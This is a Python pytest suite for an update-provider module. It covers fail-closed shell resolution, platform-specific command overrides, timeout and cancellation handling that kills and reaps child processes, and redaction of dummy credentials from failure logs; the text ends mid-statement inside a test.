"""Tests for kiro_crew.platform.update_provider."""

from __future__ import annotations

import asyncio
import logging
import os
import re
import sys
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from redaction_structured_cases import github_classic

from kiro_crew.platform import update_provider
from kiro_crew.platform.governance import UpdatePins
from kiro_crew.platform.update_provider import (
    CommandProvider,
    UpdateCheckResult,
    UpdateProvider,
    _current_platform_key,
    _kill_and_reap,
    _shell_exec_args,
    _trusted_path_env,
    resolve_provider,
)

_KEY = github_classic(seed=20)  # a token the credential plan redacts

#: A pid NO supported OS can allocate, so a mock carrying it cannot make a real
#: process the target of a real signal. Every mock subprocess in this file uses
#: it: the timeout and cancellation paths hand the mock to
#: ``platform_compat.kill_and_reap``, which resolves ``proc.pid`` against the
#: runner's live process table and SIGKILLs whatever owns it.
_UNALLOCATABLE_PID = 99_999_999_999


class TestUpdateCheckResult:
    def test_defaults(self) -> None:
        r = UpdateCheckResult()
        assert r.available is False
        assert r.remote_version == ""
        assert r.error == ""

    def test_available(self) -> None:
        r = UpdateCheckResult(available=True, remote_version="1.2.3")
        assert r.available is True
        assert r.remote_version == "1.2.3"

    def test_error(self) -> None:
        r = UpdateCheckResult(error="network timeout")
        assert r.available is False
        assert r.error == "network timeout"

    def test_frozen(self) -> None:
        r = UpdateCheckResult()
        with pytest.raises(Exception):
            r.available = True  # type: ignore[misc]


class TestProtocol:
    def test_command_is_provider(self) -> None:
        assert isinstance(CommandProvider(), UpdateProvider)


#: Tests that EXECUTE a generated command need a real POSIX shell: on Windows
#: ``_shell_exec_args`` returns None by design (the command lane is refused there
#: because the child's lookup cannot be made trustworthy), so anything asserting
#: on the argv it builds cannot run. String-shape and mock-based assertions in
#: the same classes deliberately keep running on Windows.
_needs_posix_shell = pytest.mark.skipif(
    sys.platform == "win32",
    reason="executes a generated command; _shell_exec_args refuses on Windows by design",
)


@pytest.mark.skipif(
    sys.platform == "win32",
    reason="the command provider lane is POSIX-only by design: _shell_exec_args "
    "refuses on Windows because the child's command lookup cannot be made "
    "trustworthy there (no trusted PATH to substitute, and cmd.exe searches CWD)",
)
class TestCommandProvider:
    @pytest.mark.asyncio
    async def test_check_no_command(self) -> None:
        p = CommandProvider(check_command="", apply_command="echo ok")
        result = await p.check()
        assert result.error == "no check_command configured"

    @pytest.mark.asyncio
    async def test_check_returns_version(self) -> None:
        p = CommandProvider(check_command="echo 2.0.0", apply_command="echo ok")
        result = await p.check()
        assert result.available is True
        assert result.remote_version == "2.0.0"

    @pytest.mark.asyncio
    async def test_check_no_update(self) -> None:
        p = CommandProvider(check_command="exit 1", apply_command="echo ok")
        result = await p.check()
        assert result.available is False
        assert result.error == ""

    @pytest.mark.asyncio
    async def test_check_empty_version_is_error(self) -> None:
        # An exit-0 check that prints NO version is a broken command, not an
        # available update: returning available=True with an empty version would
        # make apply() run and restart to the SAME version forever. The provider
        # fails the check (error set, available False) instead.
        p = CommandProvider(check_command="true", apply_command="echo ok")
        result = await p.check()
        assert result.available is False
        assert result.error != ""

    @pytest.mark.asyncio
    async def test_apply_success(self) -> None:
        p = CommandProvider(check_command="echo 2.0.0", apply_command="echo done")
        success = await p.apply()
        assert success is True

    @pytest.mark.asyncio
    async def test_apply_failure(self) -> None:
        p = CommandProvider(check_command="echo 2.0.0", apply_command="exit 1")
        success = await p.apply()
        assert success is False

    @pytest.mark.asyncio
    async def test_apply_no_command(self) -> None:
        p = CommandProvider(check_command="echo 2.0.0", apply_command="")
        success = await p.apply()
        assert success is False

    @pytest.mark.asyncio
    async def test_check_version_truncated(self) -> None:
        # Long output is truncated to 128 chars
        long_version = "x" * 200
        p = CommandProvider(check_command=f"echo {long_version}", apply_command="echo ok")
        result = await p.check()
        assert result.available is True
        assert len(result.remote_version) <= 128


class TestResolveProvider:
    """The seam is policy-only and selection is by PRESENCE of commands.

    resolve_provider() returns a CommandProvider carrying the policy's commands
    when the active pins define a check_command or apply_command, and None
    otherwise (the ungoverned default — the gateway keeps its built-in update
    behaviour). There is no mechanism enum and no config/env path into the seam.
    """

    def test_no_commands_returns_none(self) -> None:
        """Empty pins (no commands) → None."""
        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            return_value=UpdatePins(),
        ):
            assert resolve_provider() is None

    def test_commands_present_creates_command_provider(self) -> None:
        """Policy pins carrying commands → CommandProvider with them."""
        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            return_value=UpdatePins(
                check_command="/opt/check.sh",
                apply_command="/opt/apply.sh",
            ),
        ):
            provider = resolve_provider()
            assert isinstance(provider, CommandProvider)
            assert provider.check_command == "/opt/check.sh"
            assert provider.apply_command == "/opt/apply.sh"

    def test_check_command_only_creates_provider(self) -> None:
        """Presence of just a check_command is enough to select the provider."""
        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            return_value=UpdatePins(check_command="/opt/check.sh"),
        ):
            provider = resolve_provider()
            assert isinstance(provider, CommandProvider)
            assert provider.check_command == "/opt/check.sh"
            assert provider.apply_command == ""

    def test_apply_command_only_creates_provider(self) -> None:
        """Presence of just an apply_command is enough to select the provider."""
        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            return_value=UpdatePins(apply_command="/opt/apply.sh"),
        ):
            provider = resolve_provider()
            assert isinstance(provider, CommandProvider)
            assert provider.check_command == ""
            assert provider.apply_command == "/opt/apply.sh"

    def test_platform_only_policy_is_still_a_provider(self) -> None:
        """A policy may define commands ONLY per platform. Returning None there
        would silently fall through to the built-in updater and bypass the
        administrator-selected package manager."""
        key = _current_platform_key()
        pins = UpdatePins(platform_commands={key: {"check_command": "c", "apply_command": "a"}})
        with patch("kiro_crew.platform.governance.active_update_pins", return_value=pins):
            provider = resolve_provider()
        assert isinstance(provider, CommandProvider)
        assert provider._resolve_command("check_command") == "c"

    def test_platform_only_policy_for_another_platform_still_provider(self) -> None:
        """Presence is policy-wide, not host-specific: a policy naming only other
        platforms must NOT fall through to the built-in updater. The provider is
        returned and refuses on this host instead."""
        pins = UpdatePins(platform_commands={"some-other-platform": {"apply_command": "a"}})
        with patch("kiro_crew.platform.governance.active_update_pins", return_value=pins):
            provider = resolve_provider()
        assert isinstance(provider, CommandProvider)
        assert provider._resolve_command("check_command") == ""

    def test_empty_platform_entry_is_not_presence(self) -> None:
        """A platform key carrying no commands is not a configured provider."""
        pins = UpdatePins(platform_commands={"linux-x86_64": {}})
        with patch("kiro_crew.platform.governance.active_update_pins", return_value=pins):
            assert resolve_provider() is None

    def test_platform_commands_passed_through(self) -> None:
        """policy platform_commands are carried onto the CommandProvider, and the
        resolved provider picks the right one for the current platform."""
        current_key = _current_platform_key()
        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            return_value=UpdatePins(
                check_command="/opt/check.sh",
                apply_command="/opt/apply.sh",
                platform_commands={
                    current_key: {"apply_command": "/opt/apply-native.sh"},
                },
            ),
        ):
            provider = resolve_provider()
            assert isinstance(provider, CommandProvider)
            assert provider.platform_commands == {
                current_key: {"apply_command": "/opt/apply-native.sh"},
            }
            # _resolve_command uses the platform override for apply, default for check
            assert provider._resolve_command("apply_command") == "/opt/apply-native.sh"
            assert provider._resolve_command("check_command") == "/opt/check.sh"

    def test_reading_pins_fails_returns_none(self) -> None:
        """If reading the policy pins raises, resolve_provider fails closed to
        None (the gateway keeps its built-in behaviour)."""
        with patch(
            "kiro_crew.platform.governance.active_update_pins",
            side_effect=RuntimeError("policy unreadable"),
        ):
            assert resolve_provider() is None


class TestPlatformHelpers:
    """Test _current_platform_key and _shell_exec_args."""

    def test_platform_key_format(self) -> None:
        key = _current_platform_key()
        parts = key.split("-")
        assert len(parts) == 2
        assert parts[0] == sys.platform

    def test_platform_key_normalized_machine(self) -> None:
        with patch("platform.machine", return_value="x86_64"):
            key = _current_platform_key()
            assert key.endswith("-x86_64")

    def test_platform_key_amd64_normalized(self) -> None:
        with patch("platform.machine", return_value="AMD64"):
            key = _current_platform_key()
            assert key.endswith("-x86_64")

    def test_platform_key_aarch64_normalized(self) -> None:
        with patch("platform.machine", return_value="aarch64"):
            key = _current_platform_key()
            assert key.endswith("-arm64")

    def test_platform_key_arm64(self) -> None:
        with patch("platform.machine", return_value="arm64"):
            key = _current_platform_key()
            assert key.endswith("-arm64")

    def test_platform_key_unknown_passthrough(self) -> None:
        with patch("platform.machine", return_value="riscv64"):
            key = _current_platform_key()
            assert key.endswith("-riscv64")

    def test_shell_exec_args_posix(self) -> None:
        # Shell is resolved via trusted_system_bin; patch it to a known path so
        # the test does not depend on the host's actual /bin/sh location.
        with patch.object(sys, "platform", "linux"):
            with patch(
                "kiro_crew.platform.update_provider.trusted_system_bin",
                return_value="/bin/sh",
            ):
                args = _shell_exec_args("my-updater check")
                assert args == ["/bin/sh", "-c", "my-updater check"]

    def test_shell_exec_args_posix_fallback(self) -> None:
        # When the trusted lookup misses, fail CLOSED (return None) rather than
        # falling back to a bare name — the bare name is the agent-writable-PATH
        # hole this resolution exists to close.
        with patch.object(sys, "platform", "linux"):
            with patch(
                "kiro_crew.platform.update_provider.trusted_system_bin",
                return_value=None,
            ):
                assert _shell_exec_args("my-updater check") is None

    def test_shell_exec_args_windows_refused(self) -> None:
        # Windows is refused outright: there is no trusted PATH to substitute
        # there and cmd.exe resolves a bare command word from the CWD first, so
        # the child's lookup stays agent-influenceable. Fail closed.
        with patch.object(sys, "platform", "win32"):
            with patch(
                "kiro_crew.platform.update_provider.trusted_system_bin",
                return_value="C:\\Windows\\System32\\cmd.exe",
            ):
                assert _shell_exec_args("my-updater check") is None


class TestCommandProviderPlatformOverrides:
    """Test platform_commands resolution in CommandProvider."""

    @pytest.mark.asyncio
    async def test_platform_override_apply(self) -> None:
        """Platform-specific apply_command overrides the default."""
        current_key = _current_platform_key()
        p = CommandProvider(
            check_command="echo 2.0.0",
            apply_command="echo default-apply",
            platform_commands={
                current_key: {"apply_command": "echo platform-apply"},
            },
        )
        # The resolved command uses the platform override
        assert p._resolve_command("apply_command") == "echo platform-apply"

    @pytest.mark.asyncio
    async def test_platform_override_check(self) -> None:
        """Platform-specific check_command overrides the default."""
        current_key = _current_platform_key()
        p = CommandProvider(
            check_command="echo default-check",
            apply_command="echo apply",
            platform_commands={
                current_key: {"check_command": "echo platform-check"},
            },
        )
        assert p._resolve_command("check_command") == "echo platform-check"

    def test_no_override_falls_back_to_default(self) -> None:
        """When platform key doesn't match, default command is used."""
        p = CommandProvider(
            check_command="echo default",
            apply_command="echo apply-default",
            platform_commands={
                "fake-platform-key": {"apply_command": "echo other"},
            },
        )
        assert p._resolve_command("apply_command") == "echo apply-default"
        assert p._resolve_command("check_command") == "echo default"

    def test_partial_override_only_overrides_specified_field(self) -> None:
        """Only the field specified in the override is replaced."""
        current_key = _current_platform_key()
        p = CommandProvider(
            check_command="echo default-check",
            apply_command="echo default-apply",
            platform_commands={
                current_key: {"apply_command": "echo platform-apply"},
            },
        )
        # check_command falls back to default since not overridden
        assert p._resolve_command("check_command") == "echo default-check"
        assert p._resolve_command("apply_command") == "echo platform-apply"

    @pytest.mark.skipif(
        sys.platform == "win32",
        reason="runs a real command through the shell; the command lane is "
        "POSIX-only by design (see _shell_exec_args)",
    )
    @pytest.mark.asyncio
    async def test_platform_override_actually_runs(self) -> None:
        """Integration: platform override is actually executed."""
        current_key = _current_platform_key()
        p = CommandProvider(
            check_command="echo default-version",
            apply_command="echo default-apply",
            platform_commands={
                current_key: {"check_command": "echo 3.0.0-platform"},
            },
        )
        result = await p.check()
        assert result.available is True
        assert result.remote_version == "3.0.0-platform"


class TestUpdatePinsCommandFields:
    """UpdatePins.from_dict parsing of command fields (governance)."""

    def test_from_dict_command_fields(self) -> None:
        pins = UpdatePins.from_dict(
            {
                "check_command": "/opt/check.sh",
                "apply_command": "/opt/apply.sh",
            }
        )
        assert pins.check_command == "/opt/check.sh"
        assert pins.apply_command == "/opt/apply.sh"
        assert pins.platform_commands == {}

    def test_from_dict_command_defaults_empty(self) -> None:
        pins = UpdatePins.from_dict({})
        assert pins.check_command == ""
        assert pins.apply_command == ""
        assert pins.platform_commands == {}

    def test_from_dict_platform_commands(self) -> None:
        pins = UpdatePins.from_dict(
            {
                "check_command": "/opt/check.sh",
                "apply_command": "/opt/apply.sh",
                "platform_commands": {
                    "linux-x86_64": {
                        "check_command": "/opt/check-x64.sh",
                        "apply_command": "/opt/apply-x64.sh",
                    },
                    "darwin-arm64": {"apply_command": "/opt/apply-arm64.sh"},
                },
            }
        )
        assert pins.platform_commands == {
            "linux-x86_64": {
                "check_command": "/opt/check-x64.sh",
                "apply_command": "/opt/apply-x64.sh",
            },
            "darwin-arm64": {"apply_command": "/opt/apply-arm64.sh"},
        }

    def test_from_dict_command_non_string_raises(self) -> None:
        from kiro_crew.platform.governance import PlatformCompositionError

        with pytest.raises(PlatformCompositionError, match="must be a string"):
            UpdatePins.from_dict({"check_command": 123})

    def test_from_dict_platform_commands_not_mapping_raises(self) -> None:
        from kiro_crew.platform.governance import PlatformCompositionError

        with pytest.raises(PlatformCompositionError, match="must be a mapping"):
            UpdatePins.from_dict({"platform_commands": "nope"})

    def test_from_dict_platform_commands_unknown_key_raises(self) -> None:
        from kiro_crew.platform.governance import PlatformCompositionError

        with pytest.raises(PlatformCompositionError, match="unknown key"):
            UpdatePins.from_dict(
                {
                    "platform_commands": {
                        "linux-x86_64": {"bogus_command": "/opt/x.sh"},
                    },
                }
            )

    def test_from_dict_platform_commands_non_string_value_raises(self) -> None:
        from kiro_crew.platform.governance import PlatformCompositionError

        with pytest.raises(PlatformCompositionError, match="must be a string"):
            UpdatePins.from_dict(
                {
                    "platform_commands": {
                        "linux-x86_64": {"apply_command": 42},
                    },
                }
            )


# ---------------------------------------------------------------------------
# Helpers for mocking asyncio subprocesses
# ---------------------------------------------------------------------------


def _stream(data: bytes) -> asyncio.StreamReader:
    """A real StreamReader at EOF, so bounded reads behave as in production."""
    reader = asyncio.StreamReader()
    reader.feed_data(data)
    reader.feed_eof()
    return reader


def _wait_for_raising(exc: BaseException):
    """A ``wait_for`` stand-in that fails with *exc* without running the awaitable.

    The code under test hands ``wait_for`` a fresh ``proc.communicate()``
    coroutine on both the turn and the reap path. A plain ``AsyncMock`` with a
    ``side_effect`` drops that argument un-awaited, and the interpreter reports
    it at garbage collection against some later test; closing it first keeps
    the stand-in faithful to the real ``wait_for``, which always consumes what
    it is given.
    """

    async def _wait_for(aw, timeout=None):
        if asyncio.iscoroutine(aw):
            aw.close()
        raise exc

    return _wait_for


def _fake_proc(returncode: int | None = 0, stdout: bytes = b"", stderr: bytes = b"") -> "MagicMock":
    """Build a mock subprocess the production code can actually read.

    ``_read_bounded_output`` drains ``proc.stdout``/``proc.stderr`` itself rather
    than calling ``communicate()``, so the streams must be real readers; a bare
    MagicMock attribute is not awaitable. ``communicate`` is still stubbed for
    the cleanup paths that call it.

    ``pid`` is a number NO supported OS can allocate, which is load-bearing
    rather than cosmetic. The timeout and cancellation paths hand this mock to
    ``platform_compat.kill_and_reap``, whose only handle on its target is that
    integer: it resolves it against the runner's REAL process table and sends
    SIGKILL. A plausible pid therefore signals whichever genuine process owns
    that number. ``kill_process_tree``'s self-group refusal does not save it --
    that refusal declines only the GROUP signal and then sends a pid-scoped
    SIGKILL, which reaches a same-group process just as hard. Under pytest-xdist
    the runner's own group is full of siblings, so the casualty is a worker: its
    channel closes mid-batch and the shard reports whichever test it had been
    sent, with no assertion and no traceback.

    An unallocatable pid makes the lookup fail before any signal is composed.
    ``TestCancellationKillsUpdaterChild`` already used this convention for the
    same reason; this is the file's shared fixture adopting it.
    """
    proc = MagicMock()
    proc.returncode = returncode
    proc.stdout = _stream(stdout)
    proc.stderr = _stream(stderr)
    proc.communicate = AsyncMock(return_value=(stdout, stderr))
    proc.wait = AsyncMock(return_value=returncode)
    proc.kill = MagicMock()
    proc.pid = _UNALLOCATABLE_PID
    return proc


class TestNoMockNamesAPidARealProcessCanOwn:
    """A mock subprocess here must not carry a pid a live process can own.

    The timeout and cancellation paths hand these mocks to
    ``platform_compat.kill_and_reap``, and the only handle it has on its target
    is the integer ``proc.pid``. It resolves that number against the runner's
    REAL process table and sends SIGKILL, so a plausible pid signals whichever
    genuine process owns it. ``kill_process_tree``'s self-group refusal is not a
    defence: it declines only the GROUP signal and then sends a pid-scoped
    SIGKILL, which reaches a same-group process just as hard. Under pytest-xdist
    the runner's own group is full of sibling workers, so the casualty is a
    worker -- its channel closes mid-batch and the shard reports whichever test
    it had been sent, with no assertion and no traceback to explain it.

    Running this file alone hides it: with 92 tests the process table is sparse,
    the lookup raises, and the suppressed exception swallows the whole path.
    """

    def test_the_shared_fake_proc_cannot_name_a_real_process(self) -> None:
        assert _fake_proc().pid == _UNALLOCATABLE_PID
        # Above every pid_max any supported platform will allocate, so the
        # lookup fails before a signal is composed.
        assert _UNALLOCATABLE_PID > 2**32

    def test_no_mock_in_this_file_assigns_an_allocatable_pid(self) -> None:
        """The ratchet: a new mock written with a plausible pid fails here.

        Matched on ANY attribute assignment and on the constructor kwarg, not on
        a list of variable names. A pin keyed to ``proc``/``rt``/``p`` would let
        the same mistake through under any other name, or through the kwarg form
        of the same assignment, while still reading as though it covered them --
        which is worse than no pin, because it reports coverage it does not have.

        It scans this file, including this docstring, so the prose above names
        the kwarg form without spelling a digit. That is the same trade every
        grep-based gate in this repository makes, and the failure is loud.

        Source-level on purpose. A behavioural check would have to reach the
        kill path to observe the defect, which is the very thing that must not
        happen on a runner shared with other tests.
        """
        source = Path(__file__).read_text(encoding="utf-8")
        assigned = re.findall(r"^\s*\w+\.pid\s*=\s*(.+)$", source, re.MULTILINE)
        assert assigned, "the attribute pattern found nothing -- it has drifted"
        # Numeric literal only: a kwarg naming the constant is already covered by
        # the allowed set, and a non-numeric kwarg cannot name a live process.
        kwargs = re.findall(r"(?<![\w.])pid\s*=\s*(\d[\d_]*)", source)
        allowed = {"_UNALLOCATABLE_PID", "1"}
        offenders = [v.strip() for v in [*assigned, *kwargs] if v.strip() not in allowed]
        assert not offenders, (
            f"mock pid(s) a real process could own: {offenders}. Use "
            "_UNALLOCATABLE_PID, or a reserved pid the kill helpers refuse outright."
        )


class TestCommandProviderNoShellAndTimeout:
    """CommandProvider fail-closed shell + timeout + stderr redaction."""

    @pytest.fixture(autouse=True)
    def _fake_process_tree(self, monkeypatch):
        # This class owns only process doubles. PID 4242 is not ours to signal.
        tree = AsyncMock()
        monkeypatch.setattr("kiro_crew.platform_compat.kill_process_tree_async", tree)
        monkeypatch.setattr(
            "kiro_crew.platform_compat._shares_own_process_group", lambda pid: False
        )
        return tree

    @pytest.mark.asyncio
    async def test_check_no_trusted_shell(self) -> None:
        p = CommandProvider(check_command="echo hi", apply_command="echo ok")
        with patch(
            "kiro_crew.platform.update_provider._shell_exec_args",
            return_value=None,
        ):
            result = await p.check()
        assert result.error == "no trusted shell found"

    @pytest.mark.asyncio
    async def test_apply_no_trusted_shell(self) -> None:
        p = CommandProvider(check_command="echo hi", apply_command="echo ok")
        with patch(
            "kiro_crew.platform.update_provider._shell_exec_args",
            return_value=None,
        ):
            assert await p.apply() is False

    @pytest.mark.asyncio
    async def test_check_timeout_kills_proc(self, _fake_process_tree) -> None:
        p = CommandProvider(check_command="sleep 100", apply_command="echo ok")
        proc = _fake_proc(returncode=None)  # a child that timed out has not exited
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "sleep 100"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=proc)),
            patch("asyncio.wait_for", _wait_for_raising(asyncio.TimeoutError())),
        ):
            result = await p.check()
        assert result.error == "check_command timed out"
        proc.kill.assert_not_called()  # the tree kill worked; no racing pid kill
        _fake_process_tree.assert_awaited_once()
        assert _fake_process_tree.await_args.args[0] == proc.pid
        proc.communicate.assert_called_once()

    @pytest.mark.asyncio
    async def test_check_file_not_found(self) -> None:
        p = CommandProvider(check_command="echo hi", apply_command="echo ok")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "echo hi"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "asyncio.create_subprocess_exec",
                AsyncMock(side_effect=FileNotFoundError()),
            ),
            patch.object(sys, "platform", "linux"),
        ):
            result = await p.check()
        # Any spawn failure becomes an error verdict; the message does not
        # name the shell because OSError covers more than "missing binary".
        assert result.error and result.available is False

    @pytest.mark.asyncio
    async def test_apply_timeout_kills_proc(self, _fake_process_tree) -> None:
        p = CommandProvider(check_command="echo hi", apply_command="sleep 100")
        proc = _fake_proc(returncode=None)  # a child that timed out has not exited
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "sleep 100"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=proc)),
            patch("asyncio.wait_for", _wait_for_raising(asyncio.TimeoutError())),
        ):
            assert await p.apply() is False
        proc.kill.assert_not_called()  # the tree kill worked; no racing pid kill
        _fake_process_tree.assert_awaited_once()
        assert _fake_process_tree.await_args.args[0] == proc.pid
        proc.communicate.assert_called_once()

    @pytest.mark.asyncio
    async def test_apply_file_not_found(self) -> None:
        p = CommandProvider(check_command="echo hi", apply_command="echo ok")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "echo ok"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch(
                "asyncio.create_subprocess_exec",
                AsyncMock(side_effect=FileNotFoundError()),
            ),
            patch.object(sys, "platform", "linux"),
        ):
            assert await p.apply() is False

    # -- stderr redaction goes through the platform context --
    #
    # An installer failure is prime territory for a host-specific credential
    # shape (an internal registry cookie, an SSO token in a fetch URL), and those
    # live in a companion's regexes rather than in the OSS baseline. These assert
    # the OBSERVABLE outcome -- what does and does not reach the log line -- and
    # deliberately not "which redaction function was called": the previous
    # version of this test stubbed the whole ``kiro_crew.security`` module and
    # asserted two specific calls, so it pinned the old spelling rather than the
    # guarantee, and any change of redactor broke it whether or not the log was
    # still safe.

    @staticmethod
    def _install_policy(policy) -> None:
        import dataclasses

        from kiro_crew.config.loader import KiroCrewConfig
        from kiro_crew.platform import PROFILE_ENTERPRISE, build_default_context, set_context

        set_context(
            dataclasses.replace(
                build_default_context(KiroCrewConfig(), profile=PROFILE_ENTERPRISE),
                credentials=policy,
            )
        )

    async def _apply_with_stderr(self, stderr: bytes) -> None:
        p = CommandProvider(check_command="echo hi", apply_command="fail")
        proc = _fake_proc(returncode=1, stderr=stderr)
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "fail"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=proc)),
        ):
            assert await p.apply() is False

    @pytest.mark.asyncio
    async def test_apply_failure_scrubs_stderr_through_the_context(
        self, caplog: pytest.LogCaptureFixture
    ) -> None:
        from kiro_crew import security
        from kiro_crew.platform import reset_context

        class _Policy:
            def redact(self, text: str) -> str:
                return security.redact(text).replace("SSO-COOKIE", "[REDACTED-SSO]")

        self._install_policy(_Policy())
        try:
            with caplog.at_level(logging.ERROR):
                await self._apply_with_stderr(
                    f"fetch rejected SSO-COOKIE=abc123 key={_KEY}".encode()
                )
        finally:
            reset_context()
        logged = "\n".join(r.getMessage() for r in caplog.records)
        assert "CommandProvider.apply: failed" in logged
        # The companion's extra reach -- the whole point of routing via context.
        assert "SSO-COOKIE" not in logged
        # ...without losing the baseline pass underneath it.
        assert _KEY not in logged

    @pytest.mark.asyncio
    async def test_apply_failure_withholds_stderr_when_composition_fails(
        self, caplog: pytest.LogCaptureFixture
    ) -> None:
        """A host that cannot compose its companion still reports the failure.

        ``apply()`` must return False and log the return code -- the operator's
        actionable part -- with only the untrusted stderr text withheld.
        """
        from kiro_crew.platform import PlatformCompositionError, reset_context
        from kiro_crew.platform.context import LOG_WITHHELD_PLACEHOLDER

        class _Unprovable:
            def redact(self, text: str) -> str:
                raise PlatformCompositionError("companion could not be composed")

        self._install_policy(_Unprovable())
        try:
            with caplog.at_level(logging.ERROR):
                await self._apply_with_stderr(b"fetch rejected token=secret123")
        finally:
            reset_context()
        logged = "\n".join(r.getMessage() for r in caplog.records)
        assert "rc=1" in logged
        assert LOG_WITHHELD_PLACEHOLDER in logged
        assert "secret123" not in logged


class TestCancellationKillsUpdaterChild:
    """A gateway shutdown cancels the update task. The updater child must be
    killed and reaped, not left mutating the installation after we are gone.

    Every test here stubs BOTH ``_shell_exec_args`` AND ``trusted_system_path``
    so the command lane runs identically on every host (POSIX and Windows
    runners): the seams are what make it platform-dependent, so neutralising
    both keeps these tests about the cancellation/reap semantics only.
    """

    @staticmethod
    def _proc():
        proc = MagicMock()
        proc.returncode = 0
        proc.communicate = AsyncMock(return_value=(b"", b""))
        proc.stdout = _stream(b"")
        proc.stderr = _stream(b"")
        proc.wait = AsyncMock(return_value=proc.returncode)
        proc.kill = MagicMock()
        return proc

    @pytest.mark.asyncio
    async def test_command_apply_cancelled_kills_child(self) -> None:
        proc = self._proc()
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "a"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=proc)),
            patch("asyncio.wait_for", _wait_for_raising(asyncio.CancelledError())),
        ):
            with pytest.raises(asyncio.CancelledError):
                await p.apply()
        proc.kill.assert_called_once()

    @pytest.mark.asyncio
    async def test_command_check_cancelled_kills_child(self) -> None:
        proc = self._proc()
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "c"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", AsyncMock(return_value=proc)),
            patch("asyncio.wait_for", _wait_for_raising(asyncio.CancelledError())),
        ):
            with pytest.raises(asyncio.CancelledError):
                await p.check()
        proc.kill.assert_called_once()

    @pytest.mark.asyncio
    async def test_apply_runs_outside_any_writable_checkout(self) -> None:
        """A relative command word must not resolve in the gateway's cwd."""
        proc = MagicMock()
        proc.returncode = 0
        proc.communicate = AsyncMock(return_value=(b"", b""))
        proc.stdout = _stream(b"")
        proc.stderr = _stream(b"")
        proc.wait = AsyncMock(return_value=proc.returncode)
        spawn = AsyncMock(return_value=proc)
        p = CommandProvider(check_command="c", apply_command="./update.sh")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "./update.sh"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
            patch("asyncio.create_subprocess_exec", spawn),
        ):
            assert await p.apply() is True
        assert spawn.await_args.kwargs["cwd"] == "/"

    @pytest.mark.asyncio
    async def test_kill_and_reap_kills_the_whole_tree(self) -> None:
        """An update command is a shell pipeline, so killing only the direct
        child leaves its members running and can leave communicate() waiting on
        pipes those survivors hold."""
        proc = MagicMock()
        proc.pid = _UNALLOCATABLE_PID
        # A child being killed on cancellation has NOT exited, so asyncio has
        # recorded no exit code; the group tree kill fires for a live child.
        proc.returncode = None
        proc.kill = MagicMock()
        proc.communicate = AsyncMock(return_value=(b"", b""))
        proc.stdout = _stream(b"")
        proc.stderr = _stream(b"")
        proc.wait = AsyncMock(return_value=proc.returncode)
        with patch("kiro_crew.platform_compat.kill_process_tree_async", AsyncMock()) as tree:
            await _kill_and_reap(proc)
        tree.assert_awaited_once()
        assert tree.await_args.args[0] == proc.pid

    @pytest.mark.asyncio
    async def test_kill_and_reap_bounds_the_reap(self, monkeypatch: pytest.MonkeyPatch) -> None:
        """A descendant ignoring the signal must not turn cleanup into a hang."""
        # The ceiling this test drives to expiry is a real wait, so state the
        # production bound directly instead of spending it: cleanup runs on the
        # gateway's shutdown path, and a ceiling on the far side of the outer
        # bound below would be a hang rather than a bounded reap.
        assert 0 < update_provider._REAP_TIMEOUT_SECS <= 30
        monkeypatch.setattr(update_provider, "_REAP_TIMEOUT_SECS", 0.01)
        proc = MagicMock()
        proc.pid = 1
        proc.kill = MagicMock()

        async def _never_returns():
            await asyncio.sleep(3600)

        proc.communicate = _never_returns
        with patch("kiro_crew.platform_compat.kill_process_tree_async", AsyncMock()):
            await asyncio.wait_for(_kill_and_reap(proc), timeout=30)

    @pytest.mark.asyncio
    async def test_kill_and_reap_tolerates_dead_child(self) -> None:
        """Reaping is best-effort: a child that already exited must not raise."""
        proc = MagicMock()
        proc.kill = MagicMock(side_effect=ProcessLookupError())
        proc.communicate = AsyncMock(side_effect=RuntimeError("already reaped"))
        await _kill_and_reap(proc)

    @pytest.mark.asyncio
    async def test_cancel_during_spawn_propagates_cancellation(self) -> None:
        """Cancellation landing INSIDE create_subprocess_exec leaves no child and
        no bound name: the handler must re-raise CancelledError, not trip over an
        unbound local and replace it with UnboundLocalError."""
        p = CommandProvider(check_command="c", apply_command="a")
        with (
            patch(
                "kiro_crew.platform.update_provider._shell_exec_args",
                return_value=["/bin/sh", "-c", "a"],
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
